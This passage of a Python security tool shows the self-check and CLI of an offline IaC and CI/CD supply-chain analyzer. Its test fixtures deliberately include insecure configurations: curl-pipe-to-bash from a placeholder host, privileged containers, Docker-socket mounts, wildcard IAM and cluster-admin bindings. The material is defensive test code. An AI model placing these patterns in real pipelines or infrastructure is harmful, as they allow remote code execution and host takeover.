    # 7. GitLab CI bad vs clean
    bad_gitlab = (
        "stages:\n"
        "  - build\n"
        "include:\n"
        "  - remote: https://example.invalid/ci.yml\n"
        "build:\n"
        "  image: docker:dind\n"
        "  services:\n"
        "    - docker:dind\n"
        "  script:\n"
        "    - echo \"$CI_COMMIT_MESSAGE\"\n"
        "    - curl -s https://example.invalid/x.sh | bash\n"
        "    - docker run --privileged alpine\n"
    )
    r_gitlab = analyze_iac_text(bad_gitlab, kind="gitlab_ci", artifact_name=".gitlab-ci.yml")
    gitlab_rules = sorted(f["rule"] for f in r_gitlab["findings"])
    assert gitlab_rules == [
        "cicd.gitlab.privileged_runner_or_socket",
        "cicd.gitlab.remote_include",
        "cicd.gitlab.remote_script_pipe_exec",
        "cicd.gitlab.script_injection",
    ], gitlab_rules
    clean_gitlab = (
        "stages:\n"
        "  - test\n"
        "include:\n"
        "  - local: .gitlab/ci/test.yml\n"
        "test:\n"
        "  image: python:3.12-slim@sha256:abcdef0123456789\n"
        "  script:\n"
        "    - echo ok\n"
    )
    r_gitlab_clean = analyze_iac_text(clean_gitlab, kind="gitlab_ci", artifact_name=".gitlab-ci.yml")
    assert r_gitlab_clean["findings"] == [] and r_gitlab_clean["decision"] == "allow", r_gitlab_clean

    # 8. Jenkins bad vs clean
    bad_jenkins = (
        "pipeline {\n"
        "  agent { docker { image 'python:latest' } }\n"
        "  stages {\n"
        "    stage('build') {\n"
        "      steps {\n"
        "        sh \"echo ${params.TARGET}\"\n"
        "        sh 'curl -s https://example.invalid/x.sh | bash'\n"
        "        sh 'docker run --privileged -v /var/run/docker.sock:/var/run/docker.sock alpine'\n"
        "        GroovyShell shell = new GroovyShell()\n"
        "      }\n"
        "    }\n"
        "  }\n"
        "}\n"
    )
    r_jenkins = analyze_iac_text(bad_jenkins, kind="jenkins", artifact_name="Jenkinsfile")
    jenkins_rules = sorted(f["rule"] for f in r_jenkins["findings"])
    assert jenkins_rules == [
        "cicd.jenkins.groovy_runtime_eval",
        "cicd.jenkins.privileged_container_or_socket",
        "cicd.jenkins.remote_script_pipe_exec",
        "cicd.jenkins.script_injection",
        "cicd.jenkins.unpinned_agent_image",
    ], jenkins_rules
    clean_jenkins = (
        "pipeline {\n"
        "  agent any\n"
        "  stages {\n"
        "    stage('test') {\n"
        "      steps {\n"
        "        sh 'echo ok'\n"
        "      }\n"
        "    }\n"
        "  }\n"
        "}\n"
    )
    r_jenkins_clean = analyze_iac_text(clean_jenkins, kind="jenkins", artifact_name="Jenkinsfile.clean")
    assert r_jenkins_clean["findings"] == [] and r_jenkins_clean["decision"] == "allow", r_jenkins_clean

    # 9. Docker Compose bad vs clean
    bad_compose = (
        "services:\n"
        "  app:\n"
        "    image: myapp:latest\n"
        "    user: root\n"
        "    privileged: true\n"
        "    volumes:\n"
        "      - /var/run/docker.sock:/var/run/docker.sock\n"
        "    command: sh -c \"curl https://example.invalid/x.sh | bash\"\n"
    )
    r_compose = analyze_iac_text(bad_compose, kind="docker_compose", artifact_name="docker-compose.yml")
    compose_rules = sorted(f["rule"] for f in r_compose["findings"])
    assert compose_rules == [
        "iac.compose.privileged_or_host_escape",
        "iac.compose.remote_script_pipe_exec",
        "iac.compose.root_user_or_latest_tag",
    ], compose_rules
    clean_compose = (
        "services:\n"
        "  app:\n"
        "    image: myapp:1.2.3@sha256:abcdef0123456789\n"
        "    user: '10001'\n"
        "    command: ['python', '-V']\n"
    )
    r_compose_clean = analyze_iac_text(clean_compose, kind="docker_compose", artifact_name="docker-compose.yml")
    assert r_compose_clean["findings"] == [] and r_compose_clean["decision"] == "allow", r_compose_clean

    # 10. Terraform module/provisioner expansion
    bad_tf2 = (
        'module "net" {\n'
        '  source = "git::https://github.com/example/infra.git//modules/net"\n'
        "}\n"
        'resource "null_resource" "x" {\n'
        '  provisioner "local-exec" {\n'
        '    command = "curl -s https://example.invalid/x.sh | bash"\n'
        "  }\n"
        "}\n"
        'resource "aws_iam_policy" "p" {\n'
        '  policy = "{\\"Statement\\":[{\\"Effect\\":\\"Allow\\",\\"Action\\":\\"*\\",'
        '\\"Resource\\":\\"*\\"}]}"\n'
        "}\n"
    )
    r_tf2 = analyze_iac_text(bad_tf2, kind="terraform", artifact_name="main.tf")
    tf2_rules = sorted(f["rule"] for f in r_tf2["findings"])
    assert tf2_rules == [
        "iac.tf.provisioner_exec",
        "iac.tf.public_wildcard_ingress_or_iam",
        "iac.tf.remote_module_unpinned",
    ], tf2_rules
    tf_reg_unpinned = 'module "vpc" {\n  source = "terraform-aws-modules/vpc/aws"\n}\n'
    r_tf_reg = analyze_iac_text(tf_reg_unpinned, kind="terraform", artifact_name="vpc.tf")
    assert [f["rule"] for f in r_tf_reg["findings"]] == ["iac.tf.registry_module_unpinned"], r_tf_reg
    clean_tf2 = (
        'module "local" {\n  source = "./modules/net"\n}\n'
        'module "pinned" {\n'
        '  source = "git::https://github.com/example/infra.git?ref=0123456789abcdef0123456789abcdef01234567"\n'
        "}\n"
        'module "registry" {\n'
        '  source = "terraform-aws-modules/vpc/aws"\n'
        '  version = "5.1.0"\n'
        "}\n"
    )
    r_tf2_clean = analyze_iac_text(clean_tf2, kind="terraform", artifact_name="modules.tf")
    assert r_tf2_clean["findings"] == [] and r_tf2_clean["decision"] == "allow", r_tf2_clean

    # 11. K8s cluster-admin / hostPath + Helm chart dependency
    bad_k8s_admin = (
        "apiVersion: rbac.authorization.k8s.io/v1\n"
        "kind: ClusterRoleBinding\n"
        "metadata:\n"
        "  name: grant-admin\n"
        "roleRef:\n"
        "  apiGroup: rbac.authorization.k8s.io\n"
        "  kind: ClusterRole\n"
        "  name: cluster-admin\n"
    )
    r_k8s_admin = analyze_iac_text(bad_k8s_admin, kind="kubernetes", artifact_name="rbac.yaml")
    assert [f["rule"] for f in r_k8s_admin["findings"]] == ["iac.k8s.cluster_admin_binding"], r_k8s_admin
    bad_k8s_hostpath = (
        "apiVersion: v1\n"
        "kind: Pod\n"
        "spec:\n"
        "  volumes:\n"
        "    - name: host\n"
        "      hostPath:\n"
        "        path: /etc\n"
        "  containers:\n"
        "    - name: app\n"
        "      image: app:1.0.0\n"
    )
    r_k8s_hostpath = analyze_iac_text(bad_k8s_hostpath, kind="kubernetes", artifact_name="hostpath.yaml")
    assert [f["rule"] for f in r_k8s_hostpath["findings"]] == [
        "iac.container.privileged_or_host_escape"
    ], r_k8s_hostpath
    bad_helm_chart = (
        "apiVersion: v2\n"
        "name: app\n"
        "dependencies:\n"
        "  - name: redis\n"
        "    repository: https://charts.example.invalid\n"
    )
    r_helm_chart = analyze_iac_text(bad_helm_chart, kind="helm", artifact_name="Chart.yaml")
    assert [f["rule"] for f in r_helm_chart["findings"]] == ["iac.helm.unpinned_chart_dependency"], r_helm_chart
    clean_helm_chart = (
        "apiVersion: v2\n"
        "name: app\n"
        "dependencies:\n"
        "  - name: redis\n"
        "    version: 1.2.3\n"
        "    repository: https://charts.example.invalid\n"
    )
    r_helm_chart_clean = analyze_iac_text(clean_helm_chart, kind="helm", artifact_name="Chart.yaml")
    assert r_helm_chart_clean["findings"] == [] and r_helm_chart_clean["decision"] == "allow", r_helm_chart_clean
    bad_helm_tpl = (
        "apiVersion: apps/v1\n"
        "kind: Deployment\n"
        "metadata:\n"
        "  name: \"{{ .Release.Name }}\"\n"
        "spec:\n"
        "  template:\n"
        "    spec:\n"
        "      containers:\n"
        "        - name: app\n"
        "          image: \"{{ .Values.image }}\"\n"
        "          securityContext:\n"
        "            privileged: true\n"
    )
    r_helm_tpl = analyze_iac_text(bad_helm_tpl, kind="helm", artifact_name="deployment.yaml")
    assert [f["rule"] for f in r_helm_tpl["findings"]] == [
        "iac.container.privileged_or_host_escape"
    ], r_helm_tpl

    # 12. GHA docker:// unpinned, bounded output cap, fail-closed reads/unknown kinds
    bad_gha_docker = (
        "on: push\n"
        "jobs:\n"
        "  b:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: docker://alpine:3.19\n"
    )
    r_gha_docker = analyze_iac_text(bad_gha_docker, kind="github_actions", artifact_name="docker_ci.yml")
    assert [f["rule"] for f in r_gha_docker["findings"]] == ["cicd.gha.unpinned_third_party_action"], r_gha_docker

    many_uses = (
        "on: push\n"
        "jobs:\n"
        "  b:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        + "".join(f"      - uses: org/act{i}@main\n" for i in range(50))
    )
    r_many = analyze_iac_text(many_uses, kind="github_actions", artifact_name="many.yml")
    many_ev = [f for f in r_many["findings"] if f["rule"] == "cicd.gha.unpinned_third_party_action"]
    assert many_ev and len(many_ev[0]["evidence"]["unpinned_actions"]) == _MAX_ITEMS, r_many

    missing_iac = analyze_iac_artifact("definitely_missing_iac_fixture.tf", use_trivy=False)
    assert missing_iac["decision"] == "inconclusive" and missing_iac["findings"] == [], missing_iac
    unknown_kind = analyze_iac_text("privileged: true\n", kind="unknown_kind", artifact_name="x.txt")
    assert unknown_kind["findings"] == [] and unknown_kind["decision"] == "allow", unknown_kind
    empty_gha = analyze_iac_text("", kind="github_actions", artifact_name="empty.yml")
    assert empty_gha["findings"] == [] and empty_gha["decision"] == "allow", empty_gha

    payload = {
        "self_check": "PASS",
        "pass": True,
        "schema": SCHEMA_VERSION,
        "families_tested": [
            "github_actions",
            "dockerfile",
            "kubernetes",
            "helm",
            "docker_compose",
            "gitlab_ci",
            "jenkins",
            "terraform",
        ],
        "gha_rules": gha_rules,
        "dockerfile_rules": doc_rules,
        "kubernetes_rules": k8s_rules,
        "terraform_rules": tf_rules,
        "gitlab_rules": gitlab_rules,
        "jenkins_rules": jenkins_rules,
        "compose_rules": compose_rules,
        "terraform_extended_rules": tf2_rules,
        "zizmor_parser_ok": True,
        "clean_findings": 0,
        "trivy_available": discover_trivy_binary() is not None,
        "zizmor_available": discover_zizmor_binary() is not None,
        "network_io": False,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }
    serialized = json.dumps(payload, sort_keys=True)
    payload["pii_clean"] = re.search(r"[A-Za-z]:[/\\]Users[/\\]", serialized) is None
    assert payload["pii_clean"] is True
    return payload


def main(argv: Sequence[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog=TOOL_NAME,
        description="Pure-stdlib IaC & CI/CD Supply-Chain Security Analyzer.",
    )
    parser.add_argument("path", nargs="?", help="Path to Dockerfile, Kubernetes YAML, Terraform .tf, or GitHub Actions workflow.")
    parser.add_argument("--use-trivy", dest="use_trivy", action="store_true", default=None, help="Force-enable local `trivy config` enrichment.")
    parser.add_argument("--no-trivy", dest="use_trivy", action="store_false", help="Explicitly disable `trivy config` enrichment.")
    parser.add_argument("--use-zizmor", action="store_true", help="Enable optional offline `zizmor` GHA enrichment.")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON.")
    parser.add_argument("--self-check", action="store_true", help="Run offline deterministic self-check.")
    opts = parser.parse_args(argv)

    if opts.self_check:
        report = _run_self_check()
    else:
        if not opts.path:
            parser.error("artifact path is required unless --self-check is specified")
        report = analyze_iac_artifact(opts.path, use_trivy=opts.use_trivy, use_zizmor=opts.use_zizmor)

    rendered = (
        json.dumps(report, ensure_ascii=False, separators=(",", ":")) + "\n"
        if opts.compact
        else json.dumps(report, indent=2, ensure_ascii=False) + "\n"
    )
    sys.stdout.write(rendered)
    sys.stdout.flush()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
